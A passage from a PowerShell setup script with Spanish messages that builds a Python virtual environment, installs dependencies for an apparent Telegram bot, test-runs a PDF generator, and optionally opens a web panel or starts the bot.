    Write-Head "Entorno"
    Push-Location $Root
    try {
        $vpy = Join-Path $Root ".venv\Scripts\python.exe"
        if (-not (Test-Path $vpy)) { & $py.Source -m venv .venv }
        & $vpy -m pip install --upgrade pip --disable-pip-version-check
        & $vpy -m pip install "httpx>=0.27,<0.28" --disable-pip-version-check
        & $vpy -m pip install -r requirements.txt --disable-pip-version-check
        & $vpy -c "import telegram, reportlab, openpyxl, dotenv, PIL"
        if ($LASTEXITCODE -ne 0) { throw "Dependencias incompletas. Ejecuta deps.bat." }
        Write-Host "  OK" -ForegroundColor Green
    }
    finally { Pop-Location }
}

Write-Head "Prueba"
Push-Location $Root
try {
    & (Join-Path $Root ".venv\Scripts\python.exe") pdf_gen.py
}
finally { Pop-Location }

Write-Host ""
Write-Host "  Listo." -ForegroundColor Green
Write-Host "  Panel:  $Root\web\   (subir-netlify.bat)" -ForegroundColor Cyan
Write-Host "  Bot:    doble clic en run.bat" -ForegroundColor Cyan
Write-Host ""

if ($Abrir) { Start-Process (Join-Path $Root "web\index.html") }

if ($Run) {
    Set-Location $Root
    & (Join-Path $Root ".venv\Scripts\python.exe") preparar.py
    & (Join-Path $Root ".venv\Scripts\python.exe") bot.py
}